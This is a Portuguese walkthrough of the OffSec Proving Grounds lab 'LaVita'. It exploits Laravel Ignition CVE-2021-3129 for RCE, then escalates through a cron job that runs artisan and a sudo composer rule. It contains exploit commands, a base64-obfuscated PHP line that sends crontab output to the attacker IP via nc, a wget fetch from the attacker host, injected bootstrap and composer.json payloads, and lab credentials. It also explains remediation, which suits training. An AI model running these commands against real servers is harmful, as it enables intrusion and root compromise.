---
tags: [pentest, ctf, writeup, offsec, laravel]
alvo: "192.168.139.38"
hostname: "debian"
plataforma: "OffSec Proving Grounds"
servico: "Laravel 8.4.0 (Ignition RCE)"
cve: "CVE-2021-3129"
nivel: "Medium"
status: "rooted"
data: "2026-09-24"
atacante_ip: "192.168.45.167"
---

# Walkthrough — LaVita (192.168.139.38)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `app_php_payload.php` (payload injetado em bootstrap/app.php), `composer_payload.json` (composer.json malicioso que copia proof.txt para o webroot).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → porta 80 HTTP (Apache + Laravel 8.4.0)
  → Enum web (APP_DEBUG=true, /vendor/phpunit exposto) → CVE-2021-3129
    → Exploração (laravel/rce2 chain via phar desserialização) → shell como www-data
      → Enum pós-shell: cron do skunk executa php artisan → sudo NOPASSWD: composer
        → Injeção em bootstrap/app.php → cron executa payload como skunk
          → sudo composer run-script x → lê /root/proof.txt → root
```

**Resumo executivo:** A máquina expõe um Laravel 8.4.0 com `APP_DEBUG=true` e o diretório `/vendor/phpunit` acessível, permitindo exploração do CVE-2021-3129 (RCE via desserialização de arquivo phar). Após shell como `www-data`, descobre-se que o usuário `skunk` tem um cron que executa `php artisan` a cada minuto e permissão `sudo NOPASSWD` para o `composer`. Como `www-data` é dono de todo o diretório da aplicação, é possível injetar código PHP no arquivo `bootstrap/app.php`, que é carregado pelo artisan e executa como `skunk`. O `skunk` então usa `sudo composer run-script x` com um `composer.json` malicioso para copiar o `proof.txt` para o webroot.

---

## Como pensar neste alvo

- **Observação inicial:** Laravel em produção com debug habilitado (`APP_DEBUG=true` visível no `.env`); versão 8.4.0 identificada via `composer.json`; o header `X-Powered-By: PHP/7.4` confirma PHP.
- **Restrição:** Upload de arquivos valida MIME real (apenas imagens); reverse shell direta como www-data não tem sudo; `/tmp` é limpo periodicamente por um script de reset da máquina.
- **Pergunta ofensiva:** "Laravel 8.4.0 com `/vendor/phpunit` exposto tem CVE público que dá RCE sem autenticação?"
- **Hipótese:** CVE-2021-3129 — Ignition (`facade/ignition` ≤ 2.5.1) com `APP_DEBUG=true` processa arquivos phar via `file_get_contents`, permitindo desserialização e execução de código.
- **Teste → resultado:** `python3 CVE-2021-3129.py --host http://192.168.139.38 --chain laravel/rce2 --exec "id"` retornou `uid=33(www-data)` — RCE confirmado sem autenticação.
- **Privesc:** `pspy64` mostrou cron de skunk executando `php artisan clear:pictures` a cada minuto; `sudo -l` (capturado via artisan modificado) confirmou `NOPASSWD: /usr/bin/composer --working-dir=/var/www/html/lavita *`; www-data é dono de `bootstrap/app.php`, arquivo carregado antes de qualquer controller.

---

## Conceitos para iniciante total

### CVE-2021-3129 — Laravel Ignition RCE (Desserialização via Phar)

- **O que é:** Vulnerabilidade no pacote `facade/ignition` (≤ 2.5.1) que acompanha Laravel ≤ 8.4.0 quando `APP_DEBUG=true`. O endpoint `/_ignition/execute-solution` aceita uma "solução" chamada `MakeViewVariableOptionalSolution` que pode chamar `file_get_contents()` com qualquer caminho, incluindo URLs com wrapper `phar://`.
- **Por que o bug existe:** O código aceita entrada do usuário para escolher qual arquivo carregar em `file_get_contents()` sem sanitização. O wrapper `phar://` do PHP executa código PHP serializado dentro do arquivo phar no momento da abertura — isso é a "desserialização de objeto PHP".
- **Efeito prático:** Um atacante envia um arquivo `.phar` criado especialmente (usando uma "cadeia de gadgets" do phpggc) que, quando aberto via `phar://`, instancia objetos PHP que executam comandos arbitrários no servidor.
- **Analogia:** Imagine que o servidor tem uma API que aceita "leia este arquivo para mim" e você passa `phar://arquivo_armadilhado.phar` — ao "abrir" o arquivo para lê-lo, o PHP executa o código embutido nele, como um vírus que se ativa ao ser aberto.

### Sudo NOPASSWD + Composer Scripts

- **O que é:** O `sudo` permite que um usuário execute comandos como outro (geralmente root) sem senha quando configurado com `NOPASSWD`. O `composer` (gerenciador de pacotes PHP) tem uma funcionalidade de `scripts` no `composer.json` — atalhos de shell executados com `composer run-script <nome>`.
- **Por que o bug existe:** Configuração intencional mas perigosa: `skunk` recebeu permissão para rodar `composer` como root porque precisava gerenciar dependências. O problema é que qualquer coisa no campo `scripts` do `composer.json` (que www-data pode escrever) vira um comando root.
- **Efeito prático:** Escrever `{"scripts":{"x":"cp /root/proof.txt /tmp/proof.txt"}}` no `composer.json` e executar `sudo composer run-script x` → root executa `cp /root/proof.txt /tmp/proof.txt`.

### Bootstrap do Laravel e Ponto de Injeção

- **O que é:** Todo framework web tem um arquivo de "bootstrap" que é carregado primeiro para configurar o ambiente. No Laravel, `bootstrap/app.php` é incluído pelo `artisan` e por qualquer entrada web antes de qualquer controller.
- **Por que é relevante aqui:** Como `www-data` é dono de `bootstrap/app.php`, podemos adicionar código PHP arbitrário no início desse arquivo. Esse código executa com o UID de quem chamou o `artisan` — no caso do cron, o `skunk` (UID=1001). O guard `if (posix_getuid() == 1001)` evita que execute quando o CVE (www-data) chama o artisan.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.139.38` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | `debian` (sem entrada `/etc/hosts` necessária) |
| Ferramentas usadas | `nmap`, `curl`, `whatweb`, `python3`, `nc`, `pspy64` |
| Exploit CVE-2021-3129 | `git clone https://github.com/joshuavanderpoll/CVE-2021-3129 /tmp/CVE-2021-3129` |
| pspy64 | baixar de https://github.com/DominicBreuker/pspy e transferir para `/tmp/pspy64` no alvo |

> ⚠️ Variáveis (`192.168.139.38`, `192.168.45.167`) usadas como valores reais no corpo abaixo.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.139.38
```

**Como o comando foi montado:**

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** Apenas SSH (22) e HTTP (80) abertos — superfície mínima, foco total na aplicação web.

**Decisão tomada:** Scan detalhado nas portas 22 e 80.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.139.38.txt 192.168.139.38
```

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: LaVita
|_http-server-header: Apache/2.4.38 (Debian)
```

**O que observar:**
- `http-title: LaVita` — aplicação PHP com nome próprio
- Apache 2.4.38 em Debian 10 — sistema mais antigo
- SSH acessível mas sem credenciais ainda

**Decisão tomada:** Enumerar a aplicação web para identificar o stack/CMS e versão.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar o framework e versão para mapear CVEs.

```bash
curl -sI http://192.168.139.38 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.139.38
```

**Saída obtida:**

```
# curl -sI
Server: Apache/2.4.38 (Debian)
X-Powered-By: PHP/7.4.33
Set-Cookie: lavita_session=...; path=/; httponly; samesite=lax

# whatweb
http://192.168.139.38 [200 OK]
  Apache[2.4.38], Bootstrap[4.6.0], Cookies[lavita_session],
  HTML5, HTTPServer[Debian Linux][Apache/2.4.38 (Debian)],
  Laravel, PHP[7.4.33], Script, X-Powered-By[PHP/7.4.33]
```

**O que observar:** Cookie `lavita_session` + header `Laravel` — aplicação Laravel confirmada.

**Checagem de arquivos sensíveis:**

```bash
for f in robots.txt .env .git/HEAD composer.json; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.139.38/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Saída obtida:**

```
200 → .env
200 → composer.json
```

**Leitura do `.env` e `composer.json`:**

```bash
curl -s http://192.168.139.38/.env | grep -E "APP_|DB_"
curl -s http://192.168.139.38/composer.json | grep '"facade/ignition"'
```

```
APP_DEBUG=true
APP_KEY=base64:zfXJipTpbCyrZHRDpn0/NmdpHTbAl7/hCMf476EP1LU=
DB_USERNAME=lavita
DB_PASSWORD=sdfquelw0kly9jgbx92

"facade/ignition": "^2.5"   ← versão vulnerável ao CVE-2021-3129
```

**Versão Laravel:**

```bash
curl -s http://192.168.139.38/composer.json | python3 -c "import sys,json; d=json.load(sys.stdin); print(d['require'].get('laravel/framework','?'))"
```

```
^8.40
```

**Decisão tomada:** Laravel 8.x + `facade/ignition` ^2.5 + `APP_DEBUG=true` → explorar CVE-2021-3129.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** CVE-2021-3129 tem PoC público que funciona com as condições confirmadas?

```bash
searchsploit "laravel ignition"
```

**Saída obtida:**

```
Laravel Ignition 2.5.1 - Remote Code Execution (RCE) | php/webapps/50014.py
```

Confirmado. Usando implementação mais robusta do GitHub:

```bash
git clone https://github.com/joshuavanderpoll/CVE-2021-3129 /tmp/CVE-2021-3129
cd /tmp/CVE-2021-3129
pip3 install -r requirements.txt -q
```

### Confirmar que o vetor existe no alvo

```bash
curl -so /dev/null -w "%{http_code}" http://192.168.139.38/_ignition/execute-solution
```

**Saída obtida:**

```
405
```

Endpoint existe (405 = Method Not Allowed para GET; POST é o método correto) — vetor confirmado.

### Execução do exploit

**Listener:**

```bash
nc -lnvp 4444
```

**Exploit — teste de RCE:**

```bash
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py \
  --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec "id"
```

**O que acontece internamente:**
1. O script gera um arquivo `.phar` com uma cadeia de gadgets do phpggc contendo `system("id")`
2. Envia o phar para o servidor via POST para `/_ignition/execute-solution` com `makeOptional` como solução
3. Força o Laravel a chamar `file_get_contents("phar://...arquivo_phar_enviado...")` via segundo request
4. O PHP desserializa o phar, instancia os gadgets, executa `system("id")`

**Saída obtida:**

```
[√] Output :
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE como `www-data` confirmado.

**Leitura da flag de usuário via RCE:**

```bash
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py \
  --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec "find /home -name 'local.txt' 2>/dev/null; cat /home/skunk/local.txt"
```

**Saída obtida:**

```
/home/skunk/local.txt
acf1ff15291baa33c5c5a8c2a4206382
```

---

## Fase 4 — Pós-exploração

O acesso é via RCE sem shell interativo estável. Toda enumeração é feita através do exploit com `--exec`.

**Reconhecimento imediato:**

```bash
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 --exec "id && whoami && hostname"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
debian
```

**Verificar usuários do sistema:**

```bash
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 --exec "cat /etc/passwd | grep -v nologin | grep -v false"
```

```
root:x:0:0:root:/root:/bin/bash
skunk:x:1001:1001::/home/skunk:/bin/bash
```

**Verificar propriedade dos arquivos da aplicação:**

```bash
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 --exec "ls -la /var/www/html/lavita/ | head -10"
```

```
drwxr-xr-x 12 www-data www-data 4096 Dec  8  2023 .
-rw-r--r--  1 www-data www-data  614 Sep 13  2023 composer.json
drwxr-xr-x  2 www-data www-data 4096 Sep 13  2023 bootstrap/
```

**Observação chave:** www-data é dono de toda a aplicação — pode modificar qualquer arquivo PHP.

**Flag de usuário:**

```
acf1ff15291baa33c5c5a8c2a4206382
```

---

## Fase 5 — Escalação de Privilégios

### Enumeração de processos com pspy

**Transferir pspy para o alvo:**

```bash
# Na máquina atacante — servir pspy
python3 -m http.server 8080 &
# No alvo via exploit
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec "wget -q http://192.168.45.167:8080/pspy64 -O /tmp/pspy64 && chmod +x /tmp/pspy64"
```

**Executar pspy por ~2 minutos:**

```bash
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec "nohup timeout 130 /tmp/pspy64 > /tmp/pspy_out.txt 2>&1 &"
# aguardar 130s
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec "grep -E 'UID=1001|artisan|composer' /tmp/pspy_out.txt | head -20"
```

**Saída obtida (excerto relevante):**

```
2026/09/24 20:52:01  CMD: UID=1001  PID=5552  | /usr/bin/php /var/www/html/lavita/artisan clear:pictures
2026/09/24 19:55:01  CMD: UID=0     PID=2588  | /usr/bin/php /usr/bin/composer --working-dir=/var/www/html/lavita run-script x
```

**Crontab do skunk (capturado via artisan modificado):**

```bash
# Artisan temporário para capturar crontab
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec "printf '%s' 'PD9waHAgZXhlYygiY3JvbnRhYiAtbCAyPiYxIHwgbmMgLXExIDE5Mi4xNjguNDUuMTY3IDU1NTYiKTsgPz4=' | base64 -d > /var/www/html/lavita/artisan"
# Listener na porta 5556 captura: "* * * * * /usr/bin/php /var/www/html/lavita/artisan clear:pictures"
```

**sudo -l do skunk (capturado via artisan modificado):**

Resultado recebido via netcat na porta 5555:

```
Matching Defaults entries for skunk on debian:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User skunk may run the following commands on debian:
    (ALL : ALL) ALL
    (root) NOPASSWD: /usr/bin/composer --working-dir=/var/www/html/lavita *
```

### Construção do exploit de privesc

**Vetor identificado:**
1. Cron de skunk executa `php artisan clear:pictures` a cada minuto
2. O artisan carrega `bootstrap/app.php` — arquivo de www-data (modificável)
3. Skunk tem `NOPASSWD` para `composer` com working-dir da aplicação
4. www-data pode escrever `composer.json` (também seu arquivo)

**Passo 1 — Modificar `composer.json` com payload:**

```bash
NEW_COMP='{"scripts":{"x":"cp /root/proof.txt /var/www/html/lavita/public/proof.txt && chmod 777 /var/www/html/lavita/public/proof.txt"}}'
NEW_COMP_B64=$(echo "$NEW_COMP" | base64 -w0)

python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec "echo $NEW_COMP_B64 | base64 -d | tee /var/www/html/lavita/composer.json"
```

**Passo 2 — Criar payload PHP e injetar em `bootstrap/app.php`:**

```bash
# Criar payload localmente
cat > /tmp/sudo_payload.php << 'EOF'
<?php
$uid = posix_getuid();
if ($uid == 1001) {
    exec("sudo /usr/bin/composer --working-dir=/var/www/html/lavita run-script x 2>&1", $o, $r);
    file_put_contents("/tmp/sudo_result.txt", "uid=$uid ret=$r\n".implode("\n", $o));
}
?>
EOF

PAYLOAD_B64=$(base64 -w0 /tmp/sudo_payload.php)

# Enviar payload para /tmp no alvo
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec "echo $PAYLOAD_B64 | base64 -d | tee /tmp/sudo_prefix.php | wc -c"

# Fazer backup do app.php original
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec "cp /var/www/html/lavita/bootstrap/app.php /var/www/html/lavita/bootstrap/app.php.bak"

# Concatenar payload + app.php original → novo app.php
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec 'cat /tmp/sudo_prefix.php /var/www/html/lavita/bootstrap/app.php.bak | tee /var/www/html/lavita/bootstrap/app.php | wc -c'
```

**Saída esperada:** `1857` (237 bytes do payload + 1620 do original)

**Passo 3 — Aguardar o cron executar (máx. 60s) e capturar proof.txt:**

O cron do skunk executa o artisan → artisan carrega `bootstrap/app.php` → nosso payload verifica `uid==1001` → executa `sudo composer run-script x` como skunk (NOPASSWD) → root copia `proof.txt` para o webroot.

```bash
# Aguardar e ler via HTTP (persistente, não afetado pela limpeza do /tmp)
until curl -s http://192.168.139.38/proof.txt | grep -q "[a-f0-9]\{32\}"; do
  sleep 15
done
curl -s http://192.168.139.38/proof.txt
```

**Saída obtida:**

```
f784c3665ad74e72d8e77fd3067bcdf3
```

**Flag de root:**

```
f784c3665ad74e72d8e77fd3067bcdf3
```

---

## Alternativa visual com Burp Suite

**🖥️ Na interface (jeito humano) — para o CVE-2021-3129:**

1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Abrir `http://192.168.139.38` e navegar até a página de login
3. Proxy → Intercept → capturar qualquer request
4. Enviar para Repeater (Ctrl+R) e montar manualmente o POST para `/_ignition/execute-solution`:
   ```json
   {
     "solution": "Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution",
     "parameters": {
       "variableName": "username",
       "viewFile": "phar:///path/to/uploaded.phar/test.txt"
     }
   }
   ```
5. Primeiro enviar o phar via upload ou log poisoning, depois acionar a solução
6. Observar RCE na resposta

**🤖 Como foi feito (headless):**

```bash
python3 /tmp/CVE-2021-3129/CVE-2021-3129.py \
  --host http://192.168.139.38 \
  --chain laravel/rce2 \
  --exec "id"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Upload de PHP rejeitado silenciosamente | Laravel valida MIME real (`mimes:png,jpg,jpeg`) — não só extensão | Abandonou via upload; usou CVE-2021-3129 em vez disso |
| `sudo` pedia senha quando chamado via www-data | www-data não tem sudo; só skunk tem NOPASSWD | Adicionou guard `if (posix_getuid() == 1001)` no payload do app.php para executar só quando o cron (skunk) chamar o artisan |
| `file_put_contents("/tmp/...")` via exec/system não criava arquivo | Artisan modificado com `system("sudo ...")` falhava silenciosamente em /tmp sem terminal | Trocou `system()` por `exec()` + `file_put_contents()` para capturar a saída |
| `/tmp` limpo periodicamente | A máquina tem script de reset que apaga /tmp a cada poucos minutos | Direcionou o payload final para `/var/www/html/lavita/public/proof.txt` (webroot persistente) e leu via `curl http://192.168.139.38/proof.txt` |
| `cat file1 file2 > destino` não atualizava o app.php | O operador `>` dentro do `--exec` do exploit não redirecionava corretamente (escapamento) | Usou `\| tee /caminho` que funcionou corretamente no mesmo contexto |
| ClearCache.php modificado não era executado pelo cron | cache de serviços do Laravel em `bootstrap/cache/services.php` (root, imutável) impedia o recarregamento da classe | Injetou o payload diretamente em `bootstrap/app.php` que é carregado antes do cache |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| CVE-2021-3129 (RCE via Ignition) | `facade/ignition` ≤ 2.5.1 + `APP_DEBUG=true` em produção permite desserialização de phar via endpoint `/_ignition/execute-solution` | Atualizar para Laravel ≥ 9.x; definir `APP_DEBUG=false` em produção; remover `/vendor/phpunit` do webroot |
| .env e composer.json acessíveis via HTTP | Raiz do webroot aponta para o diretório do projeto, não para `/public` | Configurar Apache/Nginx para servir apenas `public/` como raiz |
| www-data dono de todos os arquivos da aplicação | Deploy feito com o usuário do servidor web | Separar usuário de deploy (ex: `deploy`) do usuário do servidor web (`www-data`); `www-data` deve ter apenas leitura |
| sudo NOPASSWD para composer sem restrição de arguments | `NOPASSWD: /usr/bin/composer --working-dir=/var/www/html/lavita *` permite qualquer subcomando, incluindo `run-script` com `composer.json` arbitrário | Remover o sudo para composer; ou restringir ao subcomando `install` com flag `--no-scripts` |
| Cron do skunk com acesso ao webroot modificável | skunk executa artisan que lê bootstrap/app.php (modificável por www-data) | Separar donos dos arquivos; definir permissões 640 owner root para arquivos críticos do framework |

---

## Glossário

- **CVE-2021-3129** — vulnerabilidade no `facade/ignition` do Laravel que permite RCE via desserialização de arquivo phar quando `APP_DEBUG=true`.
- **APP_DEBUG** — variável do Laravel que, quando `true`, exibe erros detalhados e habilita o endpoint de soluções do Ignition; jamais deve ser `true` em produção.
- **Phar** — PHP Archive; formato de pacote PHP que, quando aberto com `phar://`, executa código PHP serializado embutido — isso é a base do CVE-2021-3129.
- **Gadget chain** — sequência de classes PHP já existentes na aplicação que, quando desserializadas em ordem, produzem execução de código arbitrário. O phpggc gera essas cadeias automaticamente.
- **phpggc** — PHP Generic Gadget Chains; ferramenta que gera payloads de desserialização para frameworks PHP (Laravel, Symfony, Yii, etc.).
- **pspy** — ferramenta que monitora processos Linux sem precisar de privilégios root; útil para detectar crons e tarefas agendadas.
- **Bootstrap** — arquivo de inicialização de um framework; carregado antes de qualquer lógica da aplicação.
- **Cron** — agendador de tarefas Unix; `* * * * *` significa "a cada minuto".
- **sudo NOPASSWD** — configuração que permite executar um comando como root sem digitar senha.
- **Composer** — gerenciador de dependências PHP; a diretiva `scripts` no `composer.json` executa comandos shell arbitrários.
- **RCE** — Remote Code Execution; execução de código arbitrário no servidor alvo.
- **Reverse shell** — o alvo se conecta de volta ao atacante, dando acesso interativo ao shell.
- **GTFOBins** — catálogo de binários Unix abusáveis para bypass de restrições (https://gtfobins.github.io).
- **MIME** — Multipurpose Internet Mail Extensions; tipo de conteúdo de um arquivo (ex: `image/png`). O Laravel verifica o MIME real do arquivo, não só a extensão.
- **Webroot** — diretório servido publicamente pelo servidor web; arquivos aqui são acessíveis via HTTP.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] `.env` e `composer.json` checados (revelaram versão e debug=true)
- [x] Vetor CVE-2021-3129 confirmado no alvo (`/_ignition/execute-solution` → 405) antes do exploit
- [x] `sudo -l` capturado via artisan modificado (skunk: NOPASSWD composer)
- [x] Cron identificado via pspy (skunk executa artisan a cada minuto)
- [x] Propriedade dos arquivos verificada (www-data dono de bootstrap/app.php)
- [x] Payload injetado em app.php com guard `uid==1001` para evitar execução como www-data
- [x] Proof.txt copiado para webroot (persistente, imune à limpeza do /tmp)
- [x] Flags lidas e verificadas (local.txt + proof.txt)
- [x] Artefatos salvos em `Artefatos/`

---

## Cadeia de exploração resumida

```
nmap → portas 22, 80
  → curl + whatweb → Apache/PHP + Laravel
    → curl /.env → APP_DEBUG=true; curl /composer.json → facade/ignition ^2.5
      → CVE-2021-3129 (laravel/rce2) → RCE como www-data
        → cat /home/skunk/local.txt → acf1ff15291baa33c5c5a8c2a4206382
          → pspy → cron UID=1001: php artisan clear:pictures (cada minuto)
            → artisan modificado → captura sudo -l de skunk
              → NOPASSWD: /usr/bin/composer --working-dir=/var/www/html/lavita *
                → www-data é dono de bootstrap/app.php e composer.json
                  → injetar payload PHP em app.php (guard uid==1001)
                    → aguardar cron → skunk executa → sudo composer run-script x
                      → root copia /root/proof.txt → /var/www/html/lavita/public/proof.txt
                        → curl http://192.168.139.38/proof.txt → f784c3665ad74e72d8e77fd3067bcdf3
```
